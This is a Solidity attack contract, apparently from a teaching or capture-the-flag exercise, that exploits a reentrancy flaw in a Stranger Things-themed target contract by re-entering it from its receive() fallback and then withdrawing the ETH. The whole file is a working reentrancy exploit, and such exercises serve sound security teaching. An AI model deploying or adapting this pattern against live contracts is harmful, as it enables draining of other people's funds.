// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IMindFlayerContract {
    function enterUpsideDown() external payable;
    function gatesClosed(address) external view returns (uint256);
}

/**
 * @title MindFlayerAttack
 * @dev Example attack contract to exploit the reentrancy vulnerability
 * 
 * This contract demonstrates how to exploit the MindFlayerContract's
 * reentrancy vulnerability to close multiple gates in a single transaction.
 */
contract MindFlayerAttack {
    IMindFlayerContract public target;
    uint256 public attackCount;
    uint256 public constant MAX_ATTACKS = 3;
    address public owner;
    
    event AttackExecuted(uint256 count);
    event FundsRecovered(uint256 amount);
    
    constructor(address _targetAddress) {
        target = IMindFlayerContract(_targetAddress);
        owner = msg.sender;
    }
    
    /**
     * @dev Initiate the reentrancy attack
     * This function starts the attack by calling enterUpsideDown
     */
    function attack() external payable {
        require(msg.value >= 0.01 ether, "Need at least 0.01 ETH to attack");
        require(msg.sender == owner, "Only owner can attack");
        
        attackCount = 0;
        target.enterUpsideDown{value: 0.01 ether}();
    }
    
    /**
     * @dev Fallback function that gets called during reentrancy
     * This is where the reentrancy attack happens
     */
    receive() external payable {
        if (attackCount < MAX_ATTACKS - 1) {
            attackCount++;
            emit AttackExecuted(attackCount);
            
            // Reenter the target contract
            target.enterUpsideDown{value: 0.01 ether}();
        }
    }
    
    /**
     * @dev Withdraw recovered funds
     */
    function withdraw() external {
        require(msg.sender == owner, "Only owner can withdraw");
        uint256 balance = address(this).balance;
        payable(owner).transfer(balance);
        emit FundsRecovered(balance);
    }
    
    /**
     * @dev Get contract balance
     */
    function getBalance() public view returns (uint256) {
        return address(this).balance;
    }
    
    /**
     * @dev Check how many gates were closed
     */
    function getGatesClosed() public view returns (uint256) {
        return target.gatesClosed(address(this));
    }
}
